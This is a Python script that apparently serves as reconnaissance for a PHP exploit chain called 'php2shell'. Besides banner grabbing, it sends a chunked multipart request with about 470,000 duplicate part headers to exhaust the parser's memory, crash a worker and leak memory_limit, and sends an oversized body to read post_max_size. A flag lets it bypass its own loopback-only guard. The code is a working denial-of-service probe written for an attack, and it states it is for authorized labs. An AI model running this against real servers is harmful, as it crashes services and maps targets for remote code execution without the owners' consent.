#!/usr/bin/env python3
"""Fingerprint a php2shell target without touching the exploit geometry.

Checks:
  * banner (Server / X-Powered-By / title)
  * optional: memory_limit via the header-amplification OOM
      (470k duplicate part headers ~= 148 MB of parser heap; aborts any
       limit <= 128M and prints the exact limit in the fatal error)
  * optional: post_max_size via an oversized Content-Length body

Authorized labs only.  The memory probe is the documented Chain D trigger:
it OOMs one prefork child; display_errors=On is required to read the limit.
"""
import argparse
import re
import socket
import ssl
import sys
import threading
import time
import urllib.parse

BND = b"OOMBOMBND"


class Target:
    def __init__(self, url, timeout):
        u = urllib.parse.urlsplit(url)
        if u.scheme not in ("http", "https") or not u.hostname:
            raise ValueError("URL must be http(s)://host[:port]/path")
        self.host = u.hostname
        self.port = u.port or (443 if u.scheme == "https" else 80)
        self.tls = u.scheme == "https"
        self.path = u.path or "/"
        default_port = 443 if self.tls else 80
        self.host_hdr = self.host if self.port == default_port else (
            "%s:%d" % (self.host, self.port))
        self.timeout = timeout

    def connect(self, timeout=None):
        s = socket.create_connection((self.host, self.port),
                                     timeout=timeout or self.timeout)
        if self.tls:
            s = ssl.create_default_context().wrap_socket(
                s, server_hostname=self.host)
        s.settimeout(timeout or self.timeout)
        return s

    def get(self, timeout=15):
        s = self.connect(timeout)
        try:
            s.sendall(("GET %s HTTP/1.1\r\nHost: %s\r\nConnection: close\r\n\r\n"
                       % (self.path, self.host_hdr)).encode())
            data = bytearray()
            while len(data) < (1 << 20):
                try:
                    c = s.recv(65536)
                except socket.timeout:
                    break
                if not c:
                    break
                data.extend(c)
        finally:
            s.close()
        head, _, body = bytes(data).partition(b"\r\n\r\n")
        status = 0
        m = re.match(rb"HTTP/1\.[01] (\d{3})", head)
        if m:
            status = int(m.group(1))
        hdrs = {}
        for line in head.split(b"\r\n")[1:]:
            k, _, v = line.partition(b":")
            hdrs[k.strip().lower().decode("latin1")] = v.strip().decode(
                "latin1", "replace")
        return status, hdrs, body


def read_response(sock, cap=1 << 20, timeout=60):
    buf = bytearray()
    sock.settimeout(timeout)
    while b"\r\n\r\n" not in buf and len(buf) < cap:
        c = sock.recv(65536)
        if not c:
            return bytes(buf)
        buf.extend(c)
    head, _, body = bytes(buf).partition(b"\r\n\r\n")
    hdrs = {}
    for line in head.split(b"\r\n")[1:]:
        k, _, v = line.partition(b":")
        hdrs[k.strip().lower()] = v.strip()
    out = bytearray(body)
    try:
        if hdrs.get(b"transfer-encoding", b"").lower() == b"chunked":
            while not bytes(out).endswith(b"0\r\n\r\n"):
                c = sock.recv(65536)
                if not c:
                    break
                out.extend(c)
        elif b"content-length" in hdrs:
            need = int(hdrs[b"content-length"])
            while len(out) < need:
                c = sock.recv(min(65536, need - len(out)))
                if not c:
                    break
                out.extend(c)
    except (OSError, ValueError):
        pass
    return head + b"\r\n\r\n" + bytes(out)


def chunked_bomb(target, n, timeout):
    """One multipart part whose header block is n duplicate 'x:' lines."""
    head = ("POST %s HTTP/1.1\r\nHost: %s\r\n"
            "Content-Type: multipart/form-data; boundary=%s\r\n"
            "Transfer-Encoding: chunked\r\nConnection: close\r\n\r\n"
            % (target.path, target.host_hdr, BND.decode())).encode()
    sock = target.connect(timeout)
    out = bytearray()

    def reader():
        try:
            data = read_response(sock, cap=1 << 20, timeout=timeout)
            out.extend(data)
        except OSError:
            pass

    th = threading.Thread(target=reader, daemon=True)
    th.start()
    first = b"--" + BND + b'\r\nContent-Disposition: form-data; name="big"\r\n'
    line = b"x:\n"
    try:
        sock.sendall(head)
        sock.sendall(b"%X\r\n" % len(first) + first + b"\r\n")
        batch = line * 4096
        left = n
        while left > 0:
            k = min(left, 4096)
            block = batch[:k * 3]
            sock.sendall(b"%X\r\n" % len(block) + block + b"\r\n")
            left -= k
        tail = b"\r\nZ\r\n--" + BND + b"--\r\n"
        sock.sendall(b"%X\r\n" % len(tail) + tail + b"\r\n0\r\n\r\n")
    except OSError as exc:
        print("  send stopped: %r" % (exc,), flush=True)
    th.join(timeout + 5)
    sock.close()
    return bytes(out)


def post_max_probe(target, mega, timeout):
    """Content-Length body larger than post_max_size (default 8M)."""
    body = (b"--POSTBND\r\nContent-Disposition: form-data; name=\"fill\"\r\n\r\n"
            + b"A" * (mega * 1024 * 1024) + b"\r\n--POSTBND--\r\n")
    sock = target.connect(timeout)
    out = bytearray()

    def reader():
        try:
            out.extend(read_response(sock, cap=1 << 20, timeout=timeout))
        except OSError:
            pass

    th = threading.Thread(target=reader, daemon=True)
    th.start()
    head = ("POST %s HTTP/1.1\r\nHost: %s\r\n"
            "Content-Type: multipart/form-data; boundary=POSTBND\r\n"
            "Content-Length: %d\r\nConnection: close\r\n\r\n"
            % (target.path, target.host_hdr, len(body))).encode()
    try:
        sock.sendall(head + body)
    except OSError as exc:
        print("  send stopped: %r" % (exc,), flush=True)
    th.join(timeout + 5)
    sock.close()
    return bytes(out)


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--url", required=True)
    ap.add_argument("--allow-remote", action="store_true")
    ap.add_argument("--memory-limit", action="store_true",
                    help="send the 470k-header OOM probe and read memory_limit")
    ap.add_argument("--bomb-n", type=int, default=470000)
    ap.add_argument("--post-max", action="store_true",
                    help="send a 9MB Content-Length body to read post_max_size")
    ap.add_argument("--post-max-mb", type=int, default=9)
    ap.add_argument("--timeout", type=float, default=180.0)
    args = ap.parse_args()

    target = Target(args.url, args.timeout)
    if target.host not in ("127.0.0.1", "localhost", "::1") and not args.allow_remote:
        ap.error("refusing non-loopback target without --allow-remote")

    status, hdrs, body = target.get()
    print("banner: HTTP %d" % status)
    print("  Server: %s" % hdrs.get("server", "-"))
    print("  X-Powered-By: %s" % hdrs.get("x-powered-by", "-"))
    m = re.search(rb"<title>([^<]*)", body)
    if m:
        print("  title: %s" % m.group(1).decode("latin1", "replace"))

    if args.post_max:
        print("post_max probe: %d MB body with Content-Length ..." % args.post_max_mb,
              flush=True)
        resp = post_max_probe(target, args.post_max_mb, args.timeout)
        m = re.search(rb"POST Content-Length of (\d+) bytes exceeds the limit "
                      rb"of (\d+) bytes", resp)
        if m:
            print("  post_max_size = %s bytes (content-length %s)"
                  % (m.group(2).decode(), m.group(1).decode()))
        else:
            print("  no post_max warning (limit larger, or body was parsed)")

    if args.memory_limit:
        print("memory probe: %d duplicate part headers (~%.1f MB heap) ..."
              % (args.bomb_n, args.bomb_n * 314 / 1024 / 1024), flush=True)
        t0 = time.time()
        resp = chunked_bomb(target, args.bomb_n, args.timeout)
        dt = time.time() - t0
        m = re.search(rb"Allowed memory size of (\d+) bytes exhausted "
                      rb"\(tried to allocate (\d+) bytes\)", resp, re.I)
        line = resp.split(b"\r\n", 1)[0].decode("latin1") if resp else "NO RESPONSE"
        if m:
            print("  memory_limit = %s bytes (OOM allocation %s bytes) in %.1fs"
                  % (m.group(1).decode(), m.group(2).decode(), dt))
        else:
            print("  no OOM message (status=%s, %.1fs); limit may be >128M "
                  "or display_errors is Off" % (line, dt))
        st, _, _ = target.get()
        print("  worker after probe: HTTP %d" % st)


if __name__ == "__main__":
    sys.exit(main())
